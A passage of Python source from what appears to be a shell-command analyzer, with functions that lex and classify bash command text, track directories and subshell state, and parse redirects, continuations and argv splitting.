            dirs.cwd = dirs.stack.pop()
        return
    if not operands:
        return
    target = operands[0]
    if target == "-":
        dirs.cwd, dirs.old = dirs.old, dirs.cwd
        return
    if not _NON_LITERAL.isdisjoint(target):
        return
    if target.startswith("/"):
        dest = posixpath.normpath(target)
    elif dirs.cwd:
        dest = posixpath.normpath(posixpath.join(dirs.cwd, target))
    else:
        return
    if program == "pushd":
        dirs.stack.append(dirs.cwd)
    dirs.old = dirs.cwd
    dirs.cwd = dest


def _copy_dirs(dirs: _Dirs) -> _Dirs:
    """Directory fork that still records pipeline copies on the parent list."""
    return _Dirs(
        dirs.cwd,
        dirs.old,
        list(dirs.stack),
        dirs.pipes,
        dict(dirs.assignments),
        dirs.status,
        associative_arrays=set(dirs.associative_arrays),
        variables=dict(dirs.variables),
        local_variables=[dict(local) for local in dirs.local_variables],
        functions=dict(dirs.functions),
        in_function=dirs.in_function,
        pipefail=dirs.pipefail,
        errexit=dirs.errexit,
        ignore_errexit=dirs.ignore_errexit,
        monitor=dirs.monitor,
        noexec=dirs.noexec,
        shopt_options=set(dirs.shopt_options),
        set_options=set(dirs.set_options),
        heredoc_literals=dirs.heredoc_literals,
        input_fds=dict(dirs.input_fds),
        split_names=dirs.split_names,
        hashed=dict(dirs.hashed),
        arg_zero=dirs.arg_zero,
        positional=None if dirs.positional is None else list(dirs.positional),
        loop_weight=dirs.loop_weight,
        loop_budget=dirs.loop_budget,
        loop_repeat=dirs.loop_repeat,
    )


def _new_shell_dirs(dirs: _Dirs) -> _Dirs:
    """Fork for a new shell process, which does not see the caller's ``$1``..."""
    fork = _copy_dirs(dirs)
    fork.arg_zero = fork.positional = None
    return fork


def _child_shell_dirs(dirs: _Dirs, invoked: list[str], cwd: str) -> _Dirs:
    child = _new_shell_dirs(dirs)
    child.cwd = cwd
    child.status = True
    child.input_fds.clear()
    child.hashed.clear()
    child.associative_arrays.clear()
    child.variables.clear()
    child.local_variables.clear()
    child.in_function = False
    arguments = [invoked[i] for i in _argument_indexes(invoked, {})]
    startup = _shell_startup(arguments)
    settings = startup.settings
    if startup.command and startup.operand < len(arguments):
        # ``bash -c SCRIPT NAME ARG...`` runs SCRIPT with $0=NAME and $1=ARG.
        operands = arguments[startup.operand + 1 :]
        child.arg_zero = operands[0] if operands else None
        child.positional = operands[1:]
    child.pipefail = child.errexit = child.monitor = child.noexec = False
    child.set_options = set(_DEFAULT_SET_OPTIONS)
    child.shopt_options = set(_DEFAULT_SHOPT_OPTIONS)
    _apply_option_settings(child, settings)
    child.ignore_errexit = False
    return child


def _prefix_assignments(
    tokens: list[str], literals: dict[str, str], known: _Assignments
) -> _Assignments:
    prefix: list[str] = []
    names: set[str] = set()
    for index in _argument_indexes(tokens, literals):
        token = tokens[index]
        match = _ASSIGN_WORD.fullmatch(token)
        if match is None:
            break
        prefix.append(token)
        names.add(match[1])
    if not prefix:
        return {}
    bindings = dict(known)
    _absorb_words(prefix, bindings, literals)
    return {name: bindings.get(name) for name in names}


def _known_assignments() -> _Assignments:
    scope = _SCOPE.get()
    return dict(scope.assignments) if scope is not None else {}


def _single_shell_word(value: str) -> bool:
    if not value or any(char.isspace() for char in value):
        return False
    return not any(char in value for char in ";&|()<>`")


def _hybrid_script_head(words: list[str]) -> str:
    """Return the unwrapped executable when it has a separate argument."""
    invoked = unwrap_command(words)
    if len(invoked) < 2:
        return ""
    return posixpath.basename(invoked[0]).lower()


def _hybrid_words(value: str) -> tuple[list[str], list[str]]:
    """Return restored words and the tokens that distinguish shell syntax."""
    protected, literals = _protect_shell_literals(_expand_ansi_c(value))
    tokens = _move_leading_redirects(_lex_shell(protected) or [], literals)
    return [_restore_shell_word(word, literals) for word in tokens], tokens


def _hybrid_tail_is_script(words: list[str], tokens: list[str]) -> bool:
    if _hybrid_script_head(words) in _HYBRID_SCRIPT_HEADS:
        return True
    if not words or (
        "/" in words[0] and posixpath.dirname(words[0]) not in _SYSTEM_EXECUTABLE_DIRS
    ):
        return False
    # AND-OR lists can start with a command that takes no arguments. For
    # other separators, require arguments to distinguish scripts from paths.
    # Newlines alone can be part of a literal argv entry.
    for index, token in enumerate(tokens):
        if token and all(char in ";&|\n" for char in token):
            operator = token.rstrip("\n")
            if index == 1:
                return operator in {"&&", "||"}
            return index >= 2 and bool(operator)
    return False


def _quoted_hybrid_operand(value: str, words: list[str]) -> bool:
    return len(words) == 1 and (
        "'" in value or '"' in value or re.search(r"\\[ \t]", value) is not None
    )


def _shell_noop_line(line: str) -> bool:
    return not line.strip() or line.lstrip(" \t\r").startswith("#")


def _without_leading_shell_noops(value: str) -> str:
    """Skip blank and comment lines using LF as the shell line boundary."""
    offset = 0
    for line in value.split("\n"):
        if not _shell_noop_line(line):
            return value[offset:]
        offset += len(line) + 1
    return ""


def _hash_argv_path(value: str) -> bool:
    # An explicit list element can hold a literal path, even though the same
    # spelling in packed shell text begins a comment. Keep shebangs as no-ops.
    return (
        "\n" not in value
        and not value.startswith("#!")
        and re.match(r"#[^ \t\r]*/", value) is not None
    )


def _append_redirect(redirects: list[str], operator: str, target: str) -> None:
    if operator == "&>>":
        redirects.extend((">>", target, _DescriptorRedirect(">&", "2"), "1"))
    else:
        redirects.extend((operator, target))


def _hybrid_word(token: str, literals: dict[str, str]) -> str:
    word = _restore_command_word(token, literals)
    parts: list[str] = []
    cursor = 0
    unquoted_expansion = False
    for offset, marker, expansion in _word_expansions([token], literals):
        if cursor < offset:
            literal = _restore_shell_word(token[cursor:offset], literals)
            parts.append(shlex.quote(literal))
        if expansion.source.startswith(("<(", ">(")) or not expansion.quote:
            parts.append(expansion.source)
            unquoted_expansion |= not expansion.quote
        else:
            parts.append(f'"{expansion.source}"')
        cursor = offset + len(marker)
    if not parts:
        return word
    if cursor < len(token):
        parts.append(shlex.quote(_restore_shell_word(token[cursor:], literals)))
    return _HybridWord(word, "".join(parts), unquoted_expansion=unquoted_expansion)


def _hybrid_command_words(
    tokens: list[str], literals: dict[str, str]
) -> tuple[list[str], list[str], str] | None:
    """Split a simple shell fragment, retaining any operator awaiting a target."""
    words: list[str] = []
    redirects: list[str] = []
    source = iter(tokens)
    for token in source:
        if _is_redirect(token, literals):
            operator = _restore_shell_word(token, literals)
            target = next(source, None)
            if operator not in _HYBRID_REDIRECTS:
                return None
            if target is None:
                return words, redirects, operator
            if (
                (not target and operator != "<<<")
                or _is_redirect(target, literals)
                or any(char in target for char in _SHELL_PUNCTUATION + "`")
            ):
                return None
            _append_redirect(redirects, operator, _hybrid_word(target, literals))
        else:
            if any(char in token for char in _SHELL_PUNCTUATION + "`") or any(
                not expansion.quote
                for _, _, expansion in _word_expansions([token], literals)
            ):
                return None
            words.append(token)
    return words, redirects, ""


def _split_redirect_target(target: str, operands: list[str] | None = None) -> str:
    protected, literals = _protect_shell_literals(
        _expand_ansi_c(target), capture_substitutions=True
    )
    tokens = _lex_shell(protected) or []
    if not tokens or _is_redirect(tokens[0], literals) or tokens[0] in _WORD_STOP:
        return target
    parsed = _hybrid_word(tokens[0], literals)
    if len(tokens) == 1:
        return parsed
    if operands is None:
        return target
    fragment = _hybrid_command_words(tokens[1:], literals)
    if fragment is None:
        return target
    words, redirects, operator = fragment
    if redirects or operator:
        return target
    operands.extend(_hybrid_word(word, literals) for word in words)
    return parsed


def _take_continued_entry(items: list[str], index: int) -> tuple[str, int]:
    """Keep physical continuation lines together for the quote-aware lexer."""
    lines = [items[index]]
    index += 1
    while index < len(items) and _continues_shell_line(lines[-1]):
        lines.append(items[index])
        index += 1
    return "\n".join(lines), index


def _continues_shell_line(value: str) -> bool:
    line = value.rsplit("\n", 1)[-1].removesuffix("\r")
    return (len(line) - len(line.rstrip("\\"))) % 2 == 1


def _take_redirect_target(
    items: list[str], index: int, operands: list[str] | None = None
) -> tuple[str, int]:
    """Read a redirect target, including any continued physical lines."""
    target, index = _take_continued_entry(items, index)
    return _split_redirect_target(target, operands), index


def _argv_redirect(
    items: list[str],
    index: int,
    redirects: list[str],
    operands: list[str] | None = None,
    *,
    allow_missing_target: bool = False,
) -> int:
    """Consume redirects in an entry and retain any reader operands beside them."""
    if "<" not in items[index] and ">" not in items[index]:
        return index
    item, end = _take_continued_entry(items, index)
    protected, literals = _protect_shell_literals(
        _expand_ansi_c(item), capture_substitutions=True
    )
    tokens = _lex_shell(protected) or []
    if not any(_is_redirect(token, literals) for token in tokens):
        return index
    fragment = _hybrid_command_words(tokens, literals)
    if fragment is None:
        return index
    words, pairs, operator = fragment
    restored = [_hybrid_word(token, literals) for token in words]
    if restored and (
        operands is None
        or (
            not _is_redirect(tokens[0], literals)
            and _hybrid_script_head(restored) in _HYBRID_SCRIPT_HEADS
        )
    ):
        return index
    if operator:
        if end == len(items):
            if not allow_missing_target:
                return index
            target = ""
        else:
            target, end = _take_redirect_target(
                items, end, restored if operands is not None else None
            )
        _append_redirect(pairs, operator, target)
    redirects.extend(pairs)
    if operands is not None:
        operands.extend(restored)
    return end


def _argv_redirect_prefix(
    items: list[str], redirects: list[str], *, allow_missing_target: bool = False
) -> int:
    index = 0
    while index < len(items):
        end = _argv_redirect(
            items, index, redirects, allow_missing_target=allow_missing_target
        )
        if end == index:
            break
        index = end
    return index


def _restore_hybrid_word(token: str, literals: dict[str, str]) -> str:
    for _, marker, expansion in _word_expansions([token], literals):
        token = token.replace(marker, expansion.source)
    return _restore_shell_word(token, literals)


def _hybrid_head(value: str, redirects: list[str]) -> tuple[list[str], bool, str]:
    head_text = _expand_ansi_c(value)
    protected, literals = _protect_shell_literals(head_text)
    head_tokens = _lex_shell(protected) or []
    expanded = head_text
    if any(
        token == "("
        and previous.endswith("$")
        and (
            _ASSIGN_PREFIX.match(previous)
            or (index > 0 and _is_redirect(head_tokens[index - 1], literals))
        )
        for index, (previous, token) in enumerate(pairwise(head_tokens))
    ):
        expanded = _expand_printf_subs(head_text, allow_absolute=True)
    if expanded != head_text or any(
        marker in expanded for marker in _SUBSTITUTION_OPENERS
    ):
        protected, literals = _protect_shell_literals(
            expanded, capture_substitutions=True
        )
        head_tokens = _lex_shell(protected) or []
    fragment = _hybrid_command_words(head_tokens, literals)
    if fragment is None:
        return [], False, ""
    words, pairs, operator = fragment
    redirects.extend(pairs)
    command_words = _move_leading_redirects(words, literals)
    return (
        [_hybrid_word(word, literals) for word in command_words],
        len(command_words) != len(words),
        operator,
    )


def _leading_word_redirects(
    tokens: list[str], literals: dict[str, str]
) -> list[tuple[str, str]] | None:
    """A single operand followed only by redirect/target pairs."""
    if (
        len(tokens) < 3
        or not tokens[0]
        or tokens[0] in _WORD_STOP
        or _is_redirect(tokens[0], literals)
    ):
        return None
    pairs: list[tuple[str, str]] = []
    index = 1
    while index < len(tokens):
        if not _is_redirect(tokens[index], literals) or index + 1 >= len(tokens):
            return None
        target = tokens[index + 1]
        if not target or target in _WORD_STOP or _is_redirect(target, literals):
            return None
        pairs.append((tokens[index], target))
        index += 2
    return pairs


def _hybrid_argv(
    items: list[str], *, allow_missing_target: bool = False
) -> tuple[list[str], list[str]] | None:
    """Recognize an initial executable and operand followed by argv elements."""
    redirects: list[str] = []
    head_index = _argv_redirect_prefix(
        items, redirects, allow_missing_target=allow_missing_target
    )
    if head_index == len(items):
        return None
    head_text = items[head_index]
    prefix_redirects = len(redirects)
    words, has_assignment, operator = _hybrid_head(head_text, redirects)
    if not words:
        return None
    invoked = unwrap_command(words)
    reader = bool(invoked) and posixpath.basename(invoked[0]).lower() in _HYBRID_READERS
    wrapped_reader = reader and len(invoked) < len(words)
    unquoted_head_target = any(
        isinstance(target, _HybridWord) and target.unquoted_expansion
        for target in redirects[prefix_redirects:]
    )
    operands: list[str] = []
    script_start = head_index + 1
    if operator:
        if script_start < len(items):
            target, script_start = _take_redirect_target(
                items, script_start, operands if reader else None
            )
            _append_redirect(redirects, operator, target)
        elif allow_missing_target:
            _append_redirect(redirects, operator, "")
        else:
            return None
    first_tokenized = tokenized_operands = bool(operands)
    while script_start < len(items):
        if _leading_list_operator(items[script_start]):
            break
        operand_count = len(operands)
        end = _argv_redirect(
            items,
            script_start,
            redirects,
            operands if reader else None,
            allow_missing_target=allow_missing_target,
        )
        if end != script_start:
            if len(operands) > operand_count:
                first_tokenized |= not operand_count
                tokenized_operands = True
            script_start = end
            continue
        item, end = _take_continued_entry(items, script_start)
        text = _without_leading_shell_noops(item)
        if (
            (reader or redirects)
            and ("\\\n" in item or "\\\r\n" in item)
            or redirects
            and any(marker in item for marker in _SUBSTITUTION_OPENERS)
        ):
            protected, literals = _protect_shell_literals(
                _expand_printf_subs(_expand_ansi_c(text)), capture_substitutions=True
            )
            tokens = _lex_shell(protected) or []
            if len(tokens) == 1 and tokens[0] not in _WORD_STOP:
                operands.append(_hybrid_word(tokens[0], literals))
                first_tokenized |= not operand_count
                tokenized_operands = True
                script_start = end
                continue
            # Folding printf reattaches an fd-0 read after the operand.
            # ``./config </dev/null`` is still that one continued argument.
            if pairs := _leading_word_redirects(tokens, literals):
                operands.append(_hybrid_word(tokens[0], literals))
                for operator, target in pairs:
                    _append_redirect(
                        redirects,
                        _restore_shell_word(operator, literals),
                        _hybrid_word(target, literals),
                    )
                first_tokenized |= not operand_count
                tokenized_operands = True
                script_start = end
                continue
        if (
            len(text.split(maxsplit=1)) == 2
            or any(marker in text for marker in ("'", '"', "&&", "||"))
            or (unquoted_head_target and not _single_shell_word(text))
        ):
            item_words, item_tokens = _hybrid_words(text)
            if operands and _hybrid_tail_is_script(item_words, item_tokens):
                break
            # An unquoted dynamic target permits separate path arguments, but an
            # entry containing shell separators can still be an independent script.
            if unquoted_head_target and any(
                token in _WORD_STOP for token in item_tokens
            ):
                break
            if operands and _quoted_hybrid_operand(item, item_words):
                item = item_words[0]
        operands.append(item)
        script_start = end
    if not reader:
        if redirects and (
            _hybrid_script_head([*words, *operands]) == "rm"
            or any(isinstance(word, _HybridWord) for word in redirects)
            or (
                script_start < len(items)
                and _leading_list_operator(items[script_start])
            )
        ):
            return [*words, *operands, *redirects], items[script_start:]
        if redirects or has_assignment:
            return None
    if not operands:
        if redirects and reader:
            return [*words, *redirects], items[script_start:]
        return None
    if first_tokenized:
        # These operands already came from shell tokens in a redirect entry.
        return [*words, *operands, *redirects], items[script_start:]

    spaced, *tail = operands
    second = spaced.split(maxsplit=1)
    head = second[0] if second else ""
    operand_words = (
        _hybrid_words(spaced)[0]
        if len(second) == 2
        or "'" in spaced
        or '"' in spaced
        or re.search(r"\\[ \t]", spaced)
        else []
    )
    if _hybrid_script_head(operand_words) in _READERS:
        return None
    # An absolute executable in a system directory starts its own script.
    if (
        len(second) == 2
        and head.startswith("/")
        and (
            posixpath.basename(head) in _READERS
            or posixpath.dirname(head) in _SYSTEM_EXECUTABLE_DIRS
        )
    ):
        return None
    path_or_option = head.startswith("-") or "/" in head
    quoted_operand = _quoted_hybrid_operand(spaced, operand_words)
    operand_text = operand_words[0] if quoted_operand else spaced
    if operand_text.strip() and not path_or_option and not _single_shell_word(spaced):
        # A later standalone operand supports grouping the spaced value
        # with the reader. A word past a reader script belongs to that script.
        compact_operand = spaced.replace(" ", "").replace("\t", "")
        if (
            len(second) != 2
            or not any(_single_shell_word(item) for item in tail)
            or (not quoted_operand and not _single_shell_word(compact_operand))
            or second[1].lstrip().startswith("-")
            or head.lower() in _READERS | _SHELLS | _COPY_PROGRAMS | _ENV_WRAPPERS
            or head.lower() in _DIRECTORY_COMMANDS | {"command", "sudo", "env"}
        ):
            return None
        if (
            not quoted_operand
            and spaced.startswith(("'", '"'))
            and spaced[0] == spaced[-1]
        ):
            spaced = spaced[1:-1]
    if quoted_operand:
        spaced = operand_words[0]

    if wrapped_reader or redirects or has_assignment:
        prefix = words[: len(words) - len(invoked) + 1]
        head_operands = invoked[1:]
        if head_operands and not tokenized_operands and not redirects:
            head_operands = [" ".join(head_operands)]
    else:
        if len(words) < 2 or (not reader and not path_or_option):
            return None
        prefix = words[:1]
        first = head_text.split(maxsplit=1)
        head_operands = [
            " ".join(words[1:])
            if _expand_ansi_c(head_text) != head_text or len(words) == 2
            else first[1]
        ]
    return [*prefix, *head_operands, spaced, *tail, *redirects], items[script_start:]


def _command_fields(step: Step) -> Iterator[list[tuple[int, str]]]:
    """Group each command field's values and keep their source positions."""
    count = len(step.fields)
    if len(step.field_origins) == count and len(step.field_indexes) == count:
        # Trace normalization walks the arguments in reverse source order.
        rows = zip(reversed(step.field_origins), reversed(step.fields), strict=True)
    else:
        rows = zip((0,) * count, step.fields, strict=True)
    rows_with_commands = (
        (origin, field, value)
        for origin, (field, value) in rows
        if field in COMMAND_FIELDS
    )
    lists: dict[int, list[tuple[int, str, str]]] = {}
    list_origins = step.field_list_origins
    for position, (origin, field, value) in enumerate(rows_with_commands):
        if list_origins is not None and origin not in list_origins:
            # Scalar siblings share a dictionary origin, but are separate commands.
            yield [(position, value)]
        else:
            lists.setdefault(origin, []).append((position, field, value))
    for entries in lists.values():
        field = entries[0][1]
        if all(key == field for _, key, _ in entries):
            yield [(position, value) for position, _, value in entries]
        else:
            yield from ([(position, value)] for position, _, value in entries)


def _command_runs(
    entries: list[tuple[int, str]], commands_before: list[int]
) -> Iterator[list[tuple[int, str]]]:
    """Allow a hybrid reader to reach its operand across a nested command."""
    previous: list[tuple[int, str]] = []
    start = 0
    for end, (last_position, _) in enumerate(entries, 1):
        # An intervening command can split the run. An intervening field
        # containing only shell no-ops cannot split the parent's argv.
        if end < len(entries) and (
            commands_before[entries[end][0]] == commands_before[last_position + 1]
        ):
            continue
        current_start = start
        current = entries[current_start:end]
        start = end
        # A list element can supply a hash-prefixed operand even when it
        # contributes nothing to the count of active shell commands.
        operand = next(
            (
                value
                for pos, value in current
                if commands_before[pos + 1] > commands_before[pos]
                or _hash_argv_path(value)
            ),
            None,
        )
        if operand is None:
            continue
        if previous:
            # Check the entire reader prefix, including any separate operands
            # or options, before deciding whether the next entry continues it.
            first = next(
                (
                    index
                    for index, (pos, _) in enumerate(previous)
                    if commands_before[pos + 1] > commands_before[pos]
                ),
                len(previous),
            )
            head = [
                value
                for pos, value in previous[first:]
                if commands_before[pos + 1] > commands_before[pos]
                or _hash_argv_path(value)
            ]
            if head:
                head[0] = _without_leading_shell_noops(head[0])
            hybrid = (
                _hybrid_argv([*head, operand], allow_missing_target=True)
                if head
                else None
            )
            if hybrid is None and head:
                # A leading redirect can precede both the nested field and the
                # reader. Look ahead for the executable after its target.
                prefix = [*head, operand]
                if _argv_redirect_prefix(prefix, []) == len(prefix):
                    remaining = [
                        value
                        for pos, value in entries[current_start:]
                        if commands_before[pos + 1] > commands_before[pos]
                        or _hash_argv_path(value)
                    ]
                    hybrid = _hybrid_argv([*head, *remaining])
            if (
                hybrid is None
                or hybrid[1]
                or _hybrid_script_head(hybrid[0]) not in _HYBRID_READERS
            ):
                yield previous
                previous = []
        previous.extend(current)
    if previous:
        yield previous


def _hybrid_lines(value: str) -> list[str]:
    """Split packed input into candidate entries, keeping continuations intact."""
    lines: list[str] = []
    start = 0
    for match in re.finditer(r"(\\*)\r?\n", value):
        if len(match[1]) % 2 and not _shell_noop_line(value[start : match.start()]):
            continue
        lines.append(value[start : match.end()].removesuffix("\n").removesuffix("\r"))
        start = match.end()
    lines.append(value[start:])
    return lines


def _exact_argv_operator(value: str) -> bool:
    """An argv element that is exactly ``&&``, ``||``, or ``;``.

    A longer word, or one with surrounding space, is one positional operand.
    Packed shell text is not an argv element and uses ``_leading_list_operator``.
    """
    return value in {"&&", "||", ";"}


def _leading_list_operator(value: str) -> bool:
    """Recognize exact argv operators or an operator starting packed shell text."""
    text = _without_leading_shell_noops(value).lstrip(" \t\r")
    if _exact_argv_operator(text.rstrip()):
        return _exact_argv_operator(value)
    return text.startswith(("&&", "||", ";"))


def _join_split_groups(entries: list[tuple[int, str]]) -> Iterator[tuple[int, str]]:
    """Keep a continued shell group or substitution within its opening entry."""
    parts: list[str] = []
    offsets = [0]
    for _, value in entries:
        part = value + ("\n" if _continues_shell_line(value) else " ")
        parts.append(part)
        offsets.append(offsets[-1] + len(part))
    text = "".join(parts)

    start = 0
    while start < len(entries):
        position, value = entries[start]
        end = start + 1
        if "(" in value:
            syntax: list[int] = []
            _protect_shell_literals(
                value, capture_substitutions=True, syntax_offsets=syntax
            )
            opening = next(
                (
                    offset
                    for offset in syntax
                    if value[offset] == "(" and _balanced_paren(value, offset) is None
                ),
                None,
            )
            if opening is not None:
                close = _balanced_paren(text, offsets[start] + opening)
                if close is not None:
                    group = text[offsets[start] + opening : close]
                    if "\\\n" in group or "\\\r\n" in group:
                        end = bisect_left(offsets, close, lo=end)
                        value = text[offsets[start] : offsets[end] - 1]
        yield position, value
        start = end


def _split_continued_redirects(
    entries: list[tuple[int, str]],
) -> Iterator[tuple[int, str]]:
    """Expose list syntax that follows a redirect target in its final fragment."""
    items = [value for _, value in entries]
    start = 0
    while start < len(entries):
        position, value = entries[start]
        if not (_continues_shell_line(value) or "\\\n" in value or "\\\r\n" in value):
            yield position, value
            start += 1
            continue
        target, end = _take_continued_entry(items, start)
        syntax: list[int] = []
        _protect_shell_literals(
            target, capture_substitutions=True, syntax_offsets=syntax
        )
        boundary = next((offset for offset in syntax if target[offset] in ";&|"), None)
        if boundary is not None:
            prefix = target[:boundary]
            previous = items[start - 1].rstrip() if start else ""
            pending = False
            if previous.endswith((">", "<", ">|", ">&")):
                protected, literals = _protect_shell_literals(
                    previous, capture_substitutions=True
                )
                tokens = _lex_shell(protected)
                pending = bool(tokens and _is_redirect(tokens[-1], literals))
            if pending or _argv_redirect([prefix], 0, []) == 1:
                yield position, prefix
                rest = target[boundary:]
                if rest.startswith(("&&", "||")):
                    operator, command = rest[:2], rest[2:]
                elif rest.startswith(";"):
                    operator, command = ";", rest[1:]
                else:
                    operator, command = "", ""
                command = command.lstrip(" \t")
                # The reader head shares this fragment with the separator, but
                # its operand is still in the following entries. Keep the head
                # as its own word so those entries can attach.
                mark = entries[end - 1][0]
                if operator and command:
                    yield mark, operator
                    yield mark, command
                else:
                    yield mark, rest
                start = end
                continue
        yield position, value
        start += 1


def _command_run_groups(
    entries: list[tuple[int, str]],
) -> Iterator[tuple[int, str | list[str]]]:
    first_command = True
    guarded = False
    next_start = 0
    for start, (position, value) in enumerate(entries):
        if start < next_start:
            continue
        first = _without_leading_shell_noops(value)
        if not first:
            yield position, value
            continue
        rest = entries[start + 1 :]
        packed = _hybrid_lines(first)
        executable = packed[0]
        plain_argv = (
            rest
            and _single_shell_word(executable)
            and not _ASSIGN_WORD.fullmatch(executable)
            and not _exact_argv_operator(rest[0][1])
            and all(_shell_noop_line(line) for line in packed[1:])
        )
        # Try a hybrid command at each shell entry until one supplies argv.
        # The original entry is still a complete script if the shape fails.
        lines = [(position, line) for line in packed] + rest
        operands = [
            (index, line)
            for index, (_, line) in enumerate(lines)
            if not line.strip()
            or _without_leading_shell_noops(line)
            or (index >= len(packed) and _hash_argv_path(line))
        ]
        hybrid = (
            _hybrid_argv([line for _, line in operands]) if len(operands) >= 2 else None
        )
        if hybrid is None or not (
            first_command
            or guarded
            or _hybrid_script_head(hybrid[0]) in _HYBRID_READERS
            or (hybrid[1] and _leading_list_operator(hybrid[1][0]))
        ):
            if plain_argv and (
                first_command
                or guarded
                or posixpath.basename(executable) in _HYBRID_READERS
            ):
                argv = [executable, *(item for _, item in rest)]
                stop = next(
                    (
                        i
                        for i, (_, item) in enumerate(rest)
                        if _exact_argv_operator(item)
                    ),
                    len(rest),
                )
                yield position, argv[: stop + 1]
                next_start = start + 1 + stop
            else:
                yield position, value
            first_command = first.strip() == ";"
            guarded = _ends_with_guard(value)
            continue
        argv, scripts = hybrid
        yield position, argv
        if scripts:
            boundary = operands[-len(scripts)][0]
            if boundary >= len(packed) and _leading_list_operator(scripts[0]):
                next_start = start + 1 + boundary - len(packed)
                first_command = guarded = False
                continue
            if boundary < len(packed):
                # Preserve shell context across the remainder of the packed entry.
                yield position, "\n".join(packed[boundary:])
                boundary = len(packed)
            yield from lines[boundary:]
        return


def _hybrid_shell_text(word: str) -> str:
    return word.shell_text if isinstance(word, _HybridWord) else shlex.quote(word)


def _argv_shell_text(words: list[str]) -> str:
    """Keep argv boundaries when an AND-OR list guards an argv command."""
    parts: list[str] = []
    args = iter(words)
    for word in args:
        if _is_redirect(word, {}):
            descriptor = (
                word.descriptor if isinstance(word, _DescriptorRedirect) else ""
            )
            target = next(args, None)
            parts.append(descriptor + word)
            if target is not None:
                parts.append(_hybrid_shell_text(target))
        else:
            parts.append(_hybrid_shell_text(word))
    return " ".join(parts)


def _ends_with_guard(value: str) -> bool:
    if "&&" in value or "||" in value:
        _, tokens = _hybrid_words(value)
        return bool(tokens) and tokens[-1].rstrip("\n") in {"&&", "||"}
    return False


def _opens_with_redirect(value: str) -> bool:
    text = _without_leading_shell_noops(value).lstrip(" \t\r")
    if not text or text[:1] in {";", "&", "|"}:
        return False
    tokens, literals = _execution_tokens(text, capture_substitutions=True)
    return bool(tokens) and _is_redirect(tokens[0], literals)


def _ends_with_redirect_operator(value: str) -> bool:
    tokens, literals = _execution_tokens(value, capture_substitutions=True)
    return bool(tokens) and _is_redirect(tokens[-1], literals)


def _can_take_trailing_redirect(value: str) -> bool:
    """The last simple command of a list can still own a detached redirect."""
    tokens, literals = _execution_tokens(value, capture_substitutions=True)
    tokens = _separate_control_tokens(tokens)
    if not tokens or tokens[-1] in _LIST_END | _PIPES:
        return False
    if _is_redirect(tokens[-1], literals):
        return False
    return any(token in {";", "&&", "||"} for token in tokens)


def _continued_redirect_word(value: str) -> bool:
    """A redirect target is unfinished because its word ends in a continuation."""
    if not _continues_shell_line(value):
        return False
    head = value.rstrip("\\")
    tokens, literals = _execution_tokens(head, capture_substitutions=True)
    return bool(tokens) and (
        _is_redirect(tokens[-1], literals)
        or (len(tokens) >= 2 and _is_redirect(tokens[-2], literals))
    )


def _append_shell_fragment(value: str, fragment: str) -> str:
    """Append shell syntax before trailing comments."""
    if "#" in value:
        comments: list[int] = []
        _protect_shell_literals(
            value, capture_substitutions=True, comment_starts=comments
        )
        end = len(value)
        for start in reversed(comments):
            if _without_leading_shell_noops(value[start:end]):
                break
            end = start
        value = value[:end]
    return value.rstrip() + " " + fragment


def _shell_launcher_entries(
    entries: list[tuple[int, str]],
    *,
    guarded: bool,
) -> Iterator[tuple[int, str]]:
    """Keep a split script operand with the launcher that owns it."""
    index = 0
    while index < len(entries):
        position, value = entries[index]
        index += 1
        text = _without_leading_shell_noops(value)
        # An exact argv operator stays separate so it can guard the launcher
        # without losing the launcher's argument boundaries.
        if _exact_argv_operator(value) and index < len(entries) and guarded:
            tail = [item for _, item in entries[index:]]
            count, fragments = _shell_launcher_tail(value, tail)
            yield position, text
            if count and fragments:
                yield position, " ".join(fragments)
                index += count
            continue
        if index < len(entries) and text and (guarded or _ASSIGN_PREFIX.match(text)):
            tail = [item for _, item in entries[index:]]
            count, fragments = _shell_launcher_tail(value, tail)
            if count:
                value = _append_shell_fragment(value, " ".join(fragments))
                index += count
        yield position, value


def _quote_shell_fragment(word: str) -> str:
    """Quote an argv word without wrapping a fragment that is already one word."""
    quoted = "'" in word or '"' in word
    if quoted and _unmatched_quote(word) is None:
        tokens = _lex_shell(word)
        if tokens is not None and len(tokens) == 1:
            return word
    return shlex.quote(word)


def _join_shell_argv(words: list[str]) -> str:
    return " ".join(_quote_shell_fragment(word) for word in words)


def _complete_script_operand(
    text: str, tail: list[str], consumed: int
) -> tuple[str, int]:
    """Pull later fragments into a ``-c`` operand whose quotes are still open."""
    while consumed < len(tail) and _unmatched_quote(text) is not None:
        nxt = tail[consumed]
        text += "\n" + nxt if _continues_shell_line(text) else " " + nxt
        consumed += 1
    return text, consumed


def _packed_redirect_command(value: str) -> bool:
    """Recognize the hybrid form with a separate packed redirection command."""
    tokens, literals = _execution_tokens(value, capture_substitutions=True)
    return (
        len(tokens) > 2
        and tokens[0] not in {"{", "}"}
        and not _is_redirect(tokens[0], literals)
        and not any(token in _WORD_STOP for token in tokens)
        and any(_is_redirect(token, literals) for token in tokens[1:])
    )


def _shell_launcher_tail(value: str, tail: list[str]) -> tuple[int, list[str]]:
    """Collect split prefixes and argv through a launcher's script operand."""
    tokens, literals = _execution_tokens(value, capture_substitutions=True)
    tokens = _separate_control_tokens(tokens)
    split = max(
        (index for index, token in enumerate(tokens) if token in _WORD_STOP), default=-1
    )
    if split >= 0 and tokens[split] not in {"&&", "||"}:
        return 0, []
    end = next(
        (index for index, item in enumerate(tail) if _exact_argv_operator(item)),
        len(tail),
    )
    # A leading guard can precede argv, but a packed left-hand command
    # keeps the hybrid list's independent entries after the script.
    tokens = tokens[split + 1 :]
    prefix = [
        _restore_hybrid_word(tokens[i], literals)
        for i in _argument_indexes(tokens, literals)
    ]
    script = None
    if split == 0 or _single_shell_word(value):
        script = _shell_argv_script_index([*prefix, *tail[:end]])
    shell_argv = script is not None
    option_end = max(0, script - len(prefix) + 1) if script is not None else end
    end = next(
        (
            index
            for index, item in enumerate(tail[:option_end])
            if _leading_list_operator(item)
        ),
        end,
    )
    tail = tail[:end]
    consumed = 0
    fragments: list[str] = []
    while True:
        if tokens and _is_redirect(tokens[-1], literals):
            if consumed == len(tail):
                return 0, []
            target, consumed = _take_redirect_target(tail, consumed)
            fragments.append(_hybrid_shell_text(target))
        arguments = [tokens[index] for index in _argument_indexes(tokens, literals)]
        start = next(
            (i for i, word in enumerate(arguments) if not _ASSIGN_PREFIX.match(word)),
            len(arguments),
        )
        if start < len(arguments) or consumed == len(tail):
            break
        candidate = tail[consumed]
        tokens, literals = _execution_tokens(candidate, capture_substitutions=True)
        if not tokens or any(token in _WORD_STOP for token in tokens):
            return 0, []
        fragments.append(candidate)
        consumed += 1
